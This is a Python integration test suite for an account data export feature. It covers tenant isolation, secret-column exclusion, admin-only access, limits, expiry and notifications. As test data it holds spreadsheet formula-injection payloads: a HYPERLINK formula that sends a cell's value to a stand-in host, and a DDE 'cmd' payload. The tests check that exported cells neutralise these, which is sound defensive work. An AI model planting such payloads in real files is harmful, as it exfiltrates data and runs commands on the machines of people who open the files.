"""An account's data export (F19, multitenant paso 5): an administrator asks
for it, the worker writes a ZIP with a CSV per table of the account (never
another account's rows, a secret or a vector) and, when asked, its files;
it downloads for seven days and is then deleted. Every table of the
database is exported or left out with a reason."""

from __future__ import annotations

import csv
import io
import json
import os
import subprocess
import sys
import zipfile
from datetime import UTC, datetime, timedelta
from decimal import Decimal
from pathlib import Path
from typing import Any

import httpx
import pytest
import respx
from pgvector.sqlalchemy import Vector
from sqlmodel import SQLModel, select

import app.main  # noqa: F401  (every model, for the table list)
from app.core.config import clear_settings_overlay, get_settings
from app.domains.contacts.models import Contact, ContactInbox
from app.domains.conversations.models import (
    MESSAGE_TYPE_INCOMING,
    Attachment,
    Conversation,
    Message,
)
from app.domains.data_export import service as svc
from app.domains.data_export.contents import NOT_EXPORTED, SECRET, SHEETS
from app.domains.data_export.models import (
    STATUS_EXPIRED,
    STATUS_FAILED,
    STATUS_PROCESSING,
    STATUS_READY,
    DataExport,
)
from app.domains.knowledge.models import KnowledgeQuery
from app.domains.notifications.models import NOTIFICATION_TYPE_DATA_EXPORT, Notification
from app.workers import data_export as worker
from app.workers.scheduler import WorkerSettings
from tests.integration import test_knowledge as knowledge_tests
from tests.integration.test_ai_agent import _inbox

pytestmark = pytest.mark.integration

client = knowledge_tests.client
store = knowledge_tests.store
library = knowledge_tests.library

FORMULA = '=HYPERLINK("http://malo.example/?"&A1,"ver")'
PHOTO = b"\xff\xd8\xff foto del comprobante"


# ---------------------------------------------------------------------------
# What goes in
# ---------------------------------------------------------------------------
def test_every_table_is_exported_or_left_out_with_a_reason():
    tables = set(SQLModel.metadata.tables)
    exported = {s.table for s in SHEETS}
    assert not exported & set(NOT_EXPORTED)
    undecided = tables - exported - set(NOT_EXPORTED)
    assert not undecided, (
        "Decide whether these tables leave with an account's data export: add them to SHEETS "
        f"or NOT_EXPORTED in app/domains/data_export/contents.py: {sorted(undecided)}"
    )
    assert not (exported | set(NOT_EXPORTED)) - tables
    assert len({s.path for s in SHEETS}) == len(SHEETS)


def test_the_worker_finds_every_table_without_the_web_app():
    """This module imports ``app.main``; the worker does not, so
    ``load_tables`` has to reach the tables declared outside
    ``app/domains/*/models.py`` (staging, 2026-12-05: ``KeyError:
    'mcp_audit_logs'``). Checked in a fresh interpreter."""
    code = (
        "from sqlmodel import SQLModel\n"
        "from app.domains.data_export import contents, service\n"
        "service.load_tables()\n"
        "names = {s.table for s in contents.SHEETS} | set(contents.NOT_EXPORTED)\n"
        "print(sorted(n for n in names if n not in SQLModel.metadata.tables))\n"
    )
    root = Path(__file__).resolve().parents[2]
    done = subprocess.run(
        [sys.executable, "-c", code],
        cwd=root,
        env={**os.environ, "PYTHONPATH": str(root)},
        capture_output=True,
        text=True,
        timeout=120,
    )
    assert done.returncode == 0, done.stderr[-2000:]
    assert done.stdout.strip().splitlines()[-1] == "[]"


def test_sheets_name_real_columns_and_never_write_a_secret():
    for sheet in SHEETS:
        table = SQLModel.metadata.tables[sheet.table]
        named = {*sheet.columns, *sheet.drop, *(c for c in (sheet.file, sheet.file_name) if c)}
        named.add(sheet.via[0] if sheet.via else sheet.account_column)
        assert named <= set(table.c.keys()), sheet.path
        if sheet.via:
            parent = SQLModel.metadata.tables[sheet.via[1]]
            assert {"account_id", sheet.via[2]} <= set(parent.c.keys()), sheet.path
        assert not [c for c in sheet.columns if SECRET.search(c)], sheet.path
        written = svc.columns(sheet)
        assert written, sheet.path
        assert not [c.name for c in written if SECRET.search(c.name) or isinstance(c.type, Vector)], sheet.path

    def names(table: str) -> list[str]:
        return [c.name for c in svc.columns(next(s for s in SHEETS if s.table == table))]

    assert names("users") == ["id", "name", "display_name", "email", "job_title", "created_at"]
    assert "pubsub_token" not in names("contact_inboxes")
    assert "embedding" not in names("knowledge_chunks")
    assert "content" in names("knowledge_chunks")
    assert {"embedding", "embedding_gemma"}.isdisjoint(names("instagram_comment_replies"))
    assert {"sdp_offer", "sdp_answer"}.isdisjoint(names("calls"))


def test_cells_are_text_a_spreadsheet_will_not_run():
    assert svc.cell(None) == ""
    assert svc.cell(True) == "true"
    assert svc.cell(datetime(2026, 12, 5, 13, 0, tzinfo=UTC)) == "2026-12-05T13:00:00+00:00"
    assert svc.cell({"curso": "Inglés"}) == '{"curso": "Inglés"}'
    assert svc.cell(Decimal("-5.50")) == "-5.50"
    assert svc.cell(FORMULA) == "'" + FORMULA
    assert svc.cell("@SUM(A1)") == "'@SUM(A1)"
    assert svc.cell("-2+3+cmd|' /C calc'!A0") == "'-2+3+cmd|' /C calc'!A0"
    # Numbers and phone numbers keep their sign.
    assert svc.cell("+598 99 123 456") == "+598 99 123 456"
    assert svc.cell("-15") == "-15"
    assert svc.cell("hola = chau") == "hola = chau"


# ---------------------------------------------------------------------------
# An account with a bit of everything
# ---------------------------------------------------------------------------
@pytest.fixture
def exports(monkeypatch, store) -> Any:
    """The object store for the ZIPs (by URL), read through HTTP like the
    real one, next to the knowledge base's ``store``; the deletes; and the
    mail and push jobs."""
    zips: dict[str, bytes] = {}
    deleted: list[str] = []
    sent: list[tuple[str, int]] = []

    async def fake_store(account_id: int, path: Any, filename: str) -> str:
        url = f"http://minio.test/accounts/{account_id}/exports/{len(zips)}/{filename}"
        zips[url] = path.read_bytes()
        return url

    async def fake_delete(key: str) -> None:
        deleted.append(key)

    async def no_queue(export_id: int) -> None:
        return None

    async def mail(notification_id: int) -> None:
        sent.append(("mail", notification_id))

    async def push(notification_id: int) -> None:
        sent.append(("push", notification_id))

    monkeypatch.setattr(svc, "_store", fake_store)
    monkeypatch.setattr("app.core.storage.object_url", lambda key: f"http://minio.test/{key}")
    monkeypatch.setattr("app.domains.media_library.service.delete_object", fake_delete)
    monkeypatch.setattr("app.workers.data_export.enqueue_export", no_queue)
    monkeypatch.setattr("app.domains.notifications.mailer.enqueue_notification_email", mail)
    monkeypatch.setattr("app.domains.notifications.push.enqueue_notification_push", push)
    monkeypatch.setattr(get_settings(), "allow_private_outbound_urls", True)

    def serve(request: httpx.Request) -> httpx.Response:
        body = zips.get(str(request.url), store.get(str(request.url)))
        return httpx.Response(200, content=body) if body is not None else httpx.Response(404)

    with respx.mock(assert_all_called=False) as mocked:
        mocked.get(url__startswith="http://minio.test/").mock(side_effect=serve)
        yield {"zips": zips, "deleted": deleted, "sent": sent}


@pytest.fixture
async def world(db_session, library, store):
    """The knowledge base's library plus a chat with Juan: a question, a
    message that is a formula and a phone number; a photo in our store, one
    elsewhere and one the store lost. And another account."""
    owner = library["owner"]
    account_id = owner.account.id
    inbox = await _inbox(db_session, owner)
    juan = library["juan"]
    ci = ContactInbox(contact_id=juan.id, inbox_id=inbox.id, source_id="59899123456")
    db_session.add(ci)
    await db_session.flush()
    conv = Conversation(
        account_id=account_id, inbox_id=inbox.id, contact_id=juan.id, contact_inbox_id=ci.id
    )
    db_session.add(conv)
    await db_session.flush()
    messages = []
    for text in ("Hola, ¿cuánto sale el curso de Python?", FORMULA, "+598 99 123 456"):
        message = Message(
            account_id=account_id,
            inbox_id=inbox.id,
            conversation_id=conv.id,
            message_type=MESSAGE_TYPE_INCOMING,
            content=text,
        )
        db_session.add(message)
        await db_session.flush()
        messages.append(message)
    photo = f"http://minio.test/{account_id}/fotos/comprobante.jpg"
    store[photo] = PHOTO
    for url in (photo, "https://cdn.example.com/afuera.jpg", f"http://minio.test/{account_id}/fotos/perdida.jpg"):
        db_session.add(
            Attachment(
                account_id=account_id, message_id=messages[0].id, file_type=1, extension="jpg", external_url=url
            )
        )
    contract_id = library["ids"]["Contrato de Juan Pérez"]
    db_session.add(
        KnowledgeQuery(
            account_id=account_id,
            via="panel",
            user_id=owner.user.id,
            contact_id=juan.id,
            query="cuota mensual",
            document_ids=[contract_id],
        )
    )
    stranger, stranger_h = await knowledge_tests._seed_user(db_session, "export-stranger")
    db_session.add(Contact(account_id=stranger.account.id, name="Cliente de otra cuenta"))
    await db_session.flush()
    return {
        **library,
        "conv": conv,
        "stranger": stranger,
        "stranger_h": stranger_h,
        "base": f"/api/v1/accounts/{account_id}/data_exports",
    }


async def _run(db_session, export_id: int | None = None) -> dict[str, Any]:
    """The worker's task on the test's connection, in a savepoint."""
    connection = db_session.bind
    async with connection.begin_nested():
        return await worker.export_account_task({"engine": connection}, export_id)


async def _export(db_session, export_id: int) -> DataExport:
    export = await db_session.get(DataExport, export_id)
    assert export is not None
    await db_session.refresh(export)
    return export


def _unzip(data: bytes) -> dict[str, bytes]:
    with zipfile.ZipFile(io.BytesIO(data)) as zf:
        roots = {name.split("/", 1)[0] for name in zf.namelist()}
        assert len(roots) == 1  # everything in one folder
        return {name.split("/", 1)[1]: zf.read(name) for name in zf.namelist()}


def _rows(files: dict[str, bytes], path: str) -> list[dict[str, str]]:
    assert files[path].startswith(b"\xef\xbb\xbf")  # BOM, for Excel
    return list(csv.DictReader(io.StringIO(files[path].decode("utf-8-sig"))))


async def _ask(client, world, **body: Any) -> dict[str, Any]:
    r = await client.post(world["base"], json=body, headers=world["admin_h"])
    assert r.status_code == 200, r.text
    return r.json()


# ---------------------------------------------------------------------------
# The export
# ---------------------------------------------------------------------------
async def test_an_administrator_exports_the_account(client, db_session, world, exports):
    owner, base, admin_h = world["owner"], world["base"], world["admin_h"]
    asked = await _ask(client, world)
    assert (asked["status"], asked["include_files"], asked["requested_by_id"]) == (
        "pending", False, owner.user.id,
    )

    assert (await _run(db_session, asked["id"]))["exports"] == {str(asked["id"]): STATUS_READY}
    # Taken once: another run (the cron, a retried job) leaves it alone.
    assert (await _run(db_session, asked["id"]))["exports"] == {str(asked["id"]): STATUS_READY}
    assert len(exports["zips"]) == 1
    listing = (await client.get(base, headers=admin_h)).json()
    assert (listing["kept_days"], listing["per_day"]) == (7, 3)
    [shown] = listing["exports"]
    assert shown["status"] == STATUS_READY and shown["available"] is True
    assert shown["filename"] == f"alostudio-negociokb-{datetime.now(UTC):%Y-%m-%d}.zip"
    assert shown["expires_at"] - shown["finished_at"] == 7 * 24 * 3600
    assert shown["requested_by_name"]

    # The requester hears it is ready, in the bell and by mail and push.
    [note] = (
        await db_session.exec(
            select(Notification).where(Notification.notification_type == NOTIFICATION_TYPE_DATA_EXPORT)
        )
    ).all()
    assert (note.user_id, note.primary_actor_type, note.primary_actor_id) == (owner.user.id, "DataExport", asked["id"])
    assert note.meta == {"title": shown["filename"], "status": STATUS_READY}
    assert exports["sent"] == [("mail", note.id), ("push", note.id)]

    r = await client.get(f"{base}/{asked['id']}/download", headers=admin_h)
    assert r.status_code == 200, r.text
    assert r.headers["content-type"] == "application/zip"
    assert r.headers["content-disposition"] == f'attachment; filename="{shown["filename"]}"'
    assert r.headers["cache-control"] == "no-store"
    files = _unzip(r.content)

    readme = files["README.txt"].decode()
    assert "Datos de la cuenta «Negociokb» en AloStudio" in readme
    assert "No incluye los archivos" in readme
    assert "  contacts/contacts.csv: 2" in readme

    # The account's rows, never another account's.
    assert {c["name"] for c in _rows(files, "contacts/contacts.csv")} == {"Juan Pérez", "Pedro Gómez"}
    assert b"Cliente de otra cuenta" not in b"".join(files.values())
    users = _rows(files, "account/users.csv")
    assert list(users[0]) == ["id", "name", "display_name", "email", "job_title", "created_at"]
    assert owner.user.email in {u["email"] for u in users}
    assert world["stranger"].user.email not in {u["email"] for u in users}
    [account] = _rows(files, "account/account.csv")
    assert (account["id"], account["name"]) == (str(owner.account.id), "Negociokb")

    # What customers wrote, and a formula that won't run.
    messages = _rows(files, "conversations/messages.csv")
    assert [m["content"] for m in messages] == [
        "Hola, ¿cuánto sale el curso de Python?", "'" + FORMULA, "+598 99 123 456",
    ]
    [conv] = _rows(files, "conversations/conversations.csv")
    assert (conv["id"], conv["contact_id"]) == (str(world["conv"].id), str(world["juan"].id))

    # Without the files: the store's own addresses are left out, a link
    # elsewhere stays.
    attachments = _rows(files, "conversations/attachments.csv")
    assert [a["external_url"] for a in attachments] == ["", "https://cdn.example.com/afuera.jpg", ""]
    assert {a["file"] for a in attachments} == {""}
    assert not [name for name in files if "/files/" in name]

    # The knowledge base: documents, who sees them, the text read, the searches.
    docs = _rows(files, "knowledge/documents.csv")
    assert {d["title"] for d in docs} == {"Lista de precios 2027", "Contrato de Juan Pérez", "Costos y márgenes"}
    assert {(d["file_url"], d["file"]) for d in docs} == {("", "")}
    [grant] = _rows(files, "knowledge/grants.csv")
    assert grant["team_id"] == str(world["ventas"].id)
    pieces = _rows(files, "knowledge/pieces.csv")
    assert "embedding" not in pieces[0]
    assert any("Cuota mensual de 3200 pesos" in p["content"] for p in pieces)
    [query] = _rows(files, "knowledge/queries.csv")
    assert (query["query"], query["contact_id"]) == ("cuota mensual", str(world["juan"].id))

    export = await _export(db_session, asked["id"])
    assert (export.downloads, export.last_downloaded_by_id) == (1, owner.user.id)


async def test_with_the_files(client, db_session, world, exports):
    asked = await _ask(client, world, include_files=True)
    await _run(db_session, asked["id"])
    export = await _export(db_session, asked["id"])
    assert (export.status, export.missing_files) == (STATUS_READY, 1)
    files = _unzip(exports["zips"][export.file_url])

    docs = _rows(files, "knowledge/documents.csv")
    contents = {knowledge_tests.PRICES, knowledge_tests.CONTRACT, knowledge_tests.COSTS}
    for doc in docs:
        assert doc["file"] == f"knowledge/files/{doc['id']}-{doc['filename']}"
        assert files[doc["file"]] in contents
        assert doc["file_url"] == ""

    attachments = _rows(files, "conversations/attachments.csv")
    copied = [a for a in attachments if a["file"]]
    assert [a["file"] for a in copied] == [f"conversations/files/{copied[0]['id']}-comprobante.jpg"]
    assert files[copied[0]["file"]] == PHOTO
    assert [a["external_url"] for a in attachments if not a["file"]] == ["https://cdn.example.com/afuera.jpg", ""]

    readme = files["README.txt"].decode()
    assert "Incluye los archivos" in readme
    assert "perdida.jpg (HTTPStatusError)" in readme


async def test_the_readme_speaks_the_requesters_language(client, db_session, world, exports):
    owner = world["owner"]
    owner.user.ui_settings = {"locale": "en"}
    db_session.add(owner.user)
    await db_session.flush()
    asked = await _ask(client, world)
    await _run(db_session, asked["id"])
    export = await _export(db_session, asked["id"])
    readme = _unzip(exports["zips"][export.file_url])["README.txt"].decode()
    assert "Data of the account “Negociokb” in AloStudio" in readme
    assert "Rows per table:" in readme


async def test_one_at_a_time_and_three_a_day(client, db_session, world, exports):
    first = await _ask(client, world)
    busy = await client.post(world["base"], json={}, headers=world["admin_h"])
    assert busy.status_code == 409
    await _run(db_session, first["id"])
    for _ in range(2):
        await _run(db_session, (await _ask(client, world))["id"])
    fourth = await client.post(world["base"], json={}, headers=world["admin_h"])
    assert fourth.status_code == 429
    assert "3 exportaciones" in fourth.json()["message"]


async def test_only_the_accounts_administrators(client, db_session, world, exports):
    base = world["base"]
    for method in ("get", "post"):
        denied = await getattr(client, method)(base, headers=world["seller_h"], **({"json": {}} if method == "post" else {}))
        assert denied.status_code == 401
    # Not a member: as if the account did not exist.
    assert (await client.get(base, headers=world["stranger_h"])).status_code == 404

    asked = await _ask(client, world)
    await _run(db_session, asked["id"])
    stranger_base = f"/api/v1/accounts/{world['stranger'].account.id}/data_exports"
    taken = await client.get(f"{stranger_base}/{asked['id']}/download", headers=world["stranger_h"])
    assert taken.status_code == 404
    assert (await client.get(f"{base}/{asked['id']}/download", headers=world["seller_h"])).status_code == 401


async def test_an_account_without_a_plan_can_still_take_its_data(client, db_session, world, exports, monkeypatch):
    monkeypatch.setenv("MULTITENANT", "true")
    clear_settings_overlay()
    get_settings.cache_clear()
    try:
        account_id = world["owner"].account.id
        knowledge = await client.get(f"/api/v1/accounts/{account_id}/knowledge", headers=world["admin_h"])
        assert knowledge.status_code == 402
        assert (await client.get(world["base"], headers=world["admin_h"])).status_code == 200
        assert (await client.post(world["base"], json={}, headers=world["admin_h"])).status_code == 200
    finally:
        monkeypatch.delenv("MULTITENANT")
        clear_settings_overlay()
        get_settings.cache_clear()


async def test_seven_days_and_it_is_gone(client, db_session, world, exports):
    base, admin_h = world["base"], world["admin_h"]
    asked = await _ask(client, world)
    await _run(db_session, asked["id"])
    export = await _export(db_session, asked["id"])
    url, expires_at = export.file_url, export.expires_at
    assert url is not None and expires_at is not None
    assert await svc.expire(db_session, now=expires_at - timedelta(minutes=1)) == []

    # The worker's next run past the seven days deletes it.
    export.expires_at = datetime.now(UTC) - timedelta(minutes=1)
    db_session.add(export)
    await db_session.flush()
    assert (await _run(db_session))["expired"] == 1
    assert exports["deleted"] == [url.removeprefix("http://minio.test/")]
    export = await _export(db_session, asked["id"])
    assert (export.status, export.file_url) == (STATUS_EXPIRED, None)
    gone = await client.get(f"{base}/{asked['id']}/download", headers=admin_h)
    assert gone.status_code == 410
    [shown] = (await client.get(base, headers=admin_h)).json()["exports"]
    assert (shown["status"], shown["available"]) == (STATUS_EXPIRED, False)


async def test_an_administrator_deletes_it_sooner(client, db_session, world, exports):
    base, admin_h = world["base"], world["admin_h"]
    asked = await _ask(client, world)
    early = await client.delete(f"{base}/{asked['id']}", headers=admin_h)
    assert early.status_code == 409  # still being prepared
    await _run(db_session, asked["id"])
    url = (await _export(db_session, asked["id"])).file_url
    r = await client.delete(f"{base}/{asked['id']}", headers=admin_h)
    assert r.status_code == 200, r.text
    assert (r.json()["status"], r.json()["available"]) == (STATUS_EXPIRED, False)
    assert exports["deleted"] == [url.removeprefix("http://minio.test/")]
    assert (await client.get(f"{base}/{asked['id']}/download", headers=admin_h)).status_code == 410


async def test_a_stopped_worker_and_a_failure(client, db_session, world, exports, monkeypatch):
    asked = await _ask(client, world)
    export = await _export(db_session, asked["id"])
    export.status = STATUS_PROCESSING
    export.started_at = datetime.now(UTC) - svc.STALE - timedelta(minutes=1)
    db_session.add(export)
    await db_session.flush()
    assert (await _run(db_session))["stale"] == 1
    export = await _export(db_session, asked["id"])
    assert export.status == STATUS_FAILED
    assert export.error == svc.ERROR_STOPPED

    async def broken(*args: Any, **kwargs: Any) -> Any:
        raise RuntimeError("disco lleno")

    monkeypatch.setattr(svc, "write_zip", broken)
    again = await _ask(client, world)
    assert (await _run(db_session, again["id"]))["exports"] == {str(again["id"]): STATUS_FAILED}
    export = await _export(db_session, again["id"])
    assert export.error == svc.ERROR_FAILED
    assert export.file_url is None
    [note] = (
        await db_session.exec(select(Notification).where(Notification.primary_actor_id == again["id"]))
    ).all()
    assert note.meta == {"title": "", "status": STATUS_FAILED}


async def test_too_big_with_the_files(client, db_session, world, exports, monkeypatch):
    monkeypatch.setattr(svc, "MAX_BYTES", 100)
    asked = await _ask(client, world, include_files=True)
    await _run(db_session, asked["id"])
    export = await _export(db_session, asked["id"])
    assert (export.status, export.error) == (STATUS_FAILED, svc.ERROR_TOO_BIG)
    assert exports["zips"] == {}


def test_the_worker_writes_them():
    WorkerSettings.configure()
    [job] = [f for f in WorkerSettings.functions if getattr(f, "name", None) == "export_account_task"]
    assert (job.max_tries, job.timeout_s, job.keep_result_s) == (1, 3 * 3600, 0)
    [cron] = [c for c in WorkerSettings.cron_jobs if c.coroutine is worker.export_account_task]
    assert cron.minute == {3, 13, 23, 33, 43, 53}


async def test_the_notice_leads_to_the_export(db_session, world):
    from app.domains.notifications.mailer import build_notification_email
    from app.domains.notifications.push import _push_payload

    owner = world["owner"]
    notification = Notification(
        account_id=owner.account.id,
        user_id=owner.user.id,
        notification_type=NOTIFICATION_TYPE_DATA_EXPORT,
        primary_actor_type="DataExport",
        primary_actor_id=1,
        meta={"title": "alostudio-kb-2026-12-05.zip", "status": STATUS_READY},
    )
    mail = build_notification_email(notification=notification, user=owner.user, conversation=None)
    assert mail["Subject"] == "Tu exportación de datos está lista"
    assert f"/accounts/{owner.account.id}/settings/data_export" in mail.get_body(("plain",)).get_content()
    assert "alostudio-kb-2026-12-05.zip" in mail.get_body(("plain",)).get_content()
    push = json.loads(_push_payload(notification, None))
    assert (push["title"], push["body"]) == ("Exportación lista", "alostudio-kb-2026-12-05.zip")
    assert push["url"].endswith(f"/accounts/{owner.account.id}/settings/data_export")

    notification.meta = {"title": "", "status": STATUS_FAILED}
    mail = build_notification_email(notification=notification, user=owner.user, conversation=None)
    assert mail["Subject"] == "No se pudo preparar tu exportación de datos"
    assert json.loads(_push_payload(notification, None))["title"] == "La exportación falló"
